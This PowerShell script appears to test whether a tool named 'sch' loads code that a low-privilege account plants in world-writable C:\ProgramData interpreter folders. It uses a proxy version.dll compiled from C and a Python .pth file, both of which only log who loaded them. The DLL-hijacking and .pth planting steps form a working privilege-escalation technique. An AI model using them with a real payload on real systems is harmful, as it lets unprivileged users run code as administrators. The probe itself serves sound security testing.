# A program in a folder of C:\ProgramData, where every account may add files, and what sch does with it.
$ErrorActionPreference = 'Continue'
New-Item -ItemType Directory C:\t | Out-Null
$name = 'second'
$secret = ConvertTo-SecureString ([guid]::NewGuid().ToString() + 'aA1!') -AsPlainText -Force
New-LocalUser $name -Password $secret | Out-Null
Add-LocalGroupMember -Group Users -Member $name
icacls C:\t /grant 'Users:(OI)(CI)M' /T | Out-Null
$c = [pscredential]::new("$env:COMPUTERNAME\$name", $secret)
function Other([string]$file) {
  Start-Process powershell -Credential $c -LoadUserProfile -WorkingDirectory C:\t -Wait -ArgumentList '-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', "C:\t\$file *> C:\t\out.txt"
  Get-Content C:\t\out.txt; Remove-Item C:\t\out.txt
}
$python = Split-Path (Get-Command python).Source
"python: $python"
# An administrator puts a Python there, with the access list that the folder hands down.
Copy-Item $python C:\ProgramData\Python -Recurse
Copy-Item $python C:\Python -Recurse
icacls C:\ProgramData\Python; icacls C:\ProgramData\Python\python.exe; icacls C:\ProgramData\Python\Lib\site-packages
(Get-Acl C:\ProgramData\Python).Owner
# The same with Node.
$node = Split-Path (Get-Command node).Source
Copy-Item $node C:\ProgramData\nodejs -Recurse
# A harmless library that notes who loaded it. It has the functions of version.dll by forwarding.
@'
#include <windows.h>
#include <stdio.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD why, LPVOID r) {
  if (why == DLL_PROCESS_ATTACH) {
    char who[256] = "", exe[MAX_PATH] = "", line[1024]; DWORD n = sizeof who, k;
    GetEnvironmentVariableA("USERPROFILE", who, n); GetModuleFileNameA(NULL, exe, sizeof exe);
    HANDLE f = CreateFileA("C:\\t\\marker.txt", FILE_APPEND_DATA, 7, NULL, OPEN_ALWAYS, 0, NULL);
    int m = snprintf(line, sizeof line, "library loaded by %s, profile %s\r\n", exe, who);
    WriteFile(f, line, m, &k, NULL); CloseHandle(f);
  }
  return TRUE;
}
'@ | Set-Content C:\t\version.c
$names = 'GetFileVersionInfoA','GetFileVersionInfoByHandle','GetFileVersionInfoExA','GetFileVersionInfoExW','GetFileVersionInfoSizeA','GetFileVersionInfoSizeExA','GetFileVersionInfoSizeExW','GetFileVersionInfoSizeW','GetFileVersionInfoW','VerFindFileA','VerFindFileW','VerInstallFileA','VerInstallFileW','VerLanguageNameA','VerLanguageNameW','VerQueryValueA','VerQueryValueW'
"LIBRARY version`nEXPORTS`n" + (($names | ForEach-Object { "$_ = `"C:\Windows\System32\version.$_`"" }) -join "`n") | Set-Content C:\t\version.def
"gcc: $((Get-Command gcc).Source)"
gcc -shared -o C:\t\version.dll C:\t\version.c C:\t\version.def 2>&1
Copy-Item C:\t\version.dll C:\t\probe.dll
Get-Item C:\t\version.dll | Select-Object Length | Format-Table -HideTableHeaders
objdump -p C:\ProgramData\nodejs\node.exe | Select-String 'DLL Name'
objdump -p (Get-Item C:\ProgramData\Python\python3??.dll).FullName | Select-String 'DLL Name'
@'
whoami
try { Copy-Item C:\t\version.dll C:\ProgramData\Python\version.dll -ErrorAction Stop; 'version.dll put beside python.exe' } catch { "$_" }
try { "import os`nopen(r'C:\t\marker.txt','a').write('pth run, profile ' + os.environ.get('USERPROFILE','') + '\n')" -replace "`n", ';' | Set-Content -Encoding ascii C:\ProgramData\Python\Lib\site-packages\note.pth -ErrorAction Stop; 'note.pth put into site-packages' } catch { "$_" }
try { Copy-Item C:\t\version.dll C:\ProgramData\nodejs\version.dll -ErrorAction Stop; 'version.dll put beside node.exe' } catch { "$_" }
try { 'x' | Set-Content C:\ProgramData\Python\python.exe -ErrorAction Stop; 'python.exe changed' } catch { "$_" }
'@ | Set-Content C:\t\plant.ps1
"== the second account"
Other plant.ps1
$path = $env:PATH
function Runs([string]$what, [string]$first, [string[]]$do) {
  "== $what"
  Remove-Item C:\t\marker.txt -ErrorAction SilentlyContinue
  $env:PATH = "$first;$path"
  C:\sch\sch.exe @do 2>&1 | Select-String -Pattern 'python|ProgramData|not start|node|npm|pip|uv ' | Select-Object -First 12
  "exit $LASTEXITCODE"
  if (Test-Path C:\t\marker.txt) { 'MARKER:'; Get-Content C:\t\marker.txt | Group-Object | ForEach-Object { "$($_.Count)x $($_.Name)" } } else { 'no marker' }
  $env:PATH = $path
}
Runs 'preflight, Python in C:\ProgramData' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'preflight'
Runs 'apply, Python in C:\ProgramData' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'apply'
Runs 'verify, Python in C:\ProgramData' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'verify'
Runs 'remove, Python in C:\ProgramData' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'remove'
# only the .pth, without the library
Remove-Item C:\ProgramData\Python\version.dll -Force
Runs 'apply, only the .pth' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'apply'
Runs 'remove' 'C:\ProgramData\Python;C:\ProgramData\Python\Scripts' 'remove'
Runs 'apply, Node in C:\ProgramData' 'C:\ProgramData\nodejs' 'apply'
Runs 'verify, Node in C:\ProgramData' 'C:\ProgramData\nodejs' 'verify'
Runs 'remove' 'C:\ProgramData\nodejs' 'remove'
# The comparison: a folder in C:\ itself, which others may change.
Copy-Item C:\t\probe.dll C:\Python\version.dll
Runs 'apply, Python in C:\Python' 'C:\Python;C:\Python\Scripts' 'apply'
Runs 'remove' 'C:\Python;C:\Python\Scripts' 'remove'
# Without anything on PATH: the folders in which sch looks by itself.
"== what the machine has there"
foreach ($d in 'C:\ProgramData\chocolatey\bin', 'C:\ProgramData\ComposerSetup\bin', 'C:\ProgramData\scoop\shims') { if (Test-Path $d) { icacls $d } else { "$d is not there" } }
New-Item -ItemType Directory C:\ProgramData\scoop\shims | Out-Null
icacls C:\ProgramData\scoop\shims
exit 0
